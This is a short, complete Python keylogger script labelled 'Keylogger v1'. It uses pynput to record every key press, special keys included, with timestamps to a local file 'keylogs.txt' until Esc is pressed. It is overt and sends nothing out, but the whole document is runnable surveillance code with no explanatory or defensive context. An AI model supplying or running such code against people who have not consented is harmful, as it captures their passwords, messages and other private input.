import pynput.keyboard
import logging

output_file = "keylogs.txt"
logging.basicConfig(filename=output_file, level=logging.DEBUG, format='%(asctime)s: %(message)s')

def key_press(key):
    try:
        logging.info(f'Pressed: {key.char}')
    except AttributeError:
        logging.info(f'Special key: {key}')

def key_release(key):
    if key == pynput.keyboard.Key.esc:
        return False
    
print("Keylogger v1. 'Esc' to stop.")
with pynput.keyboard.Listener(on_press=key_press,on_release=key_release) as listener:
    listener.join()
print(f'Keylogger v1 stopped. Saved to {output_file}')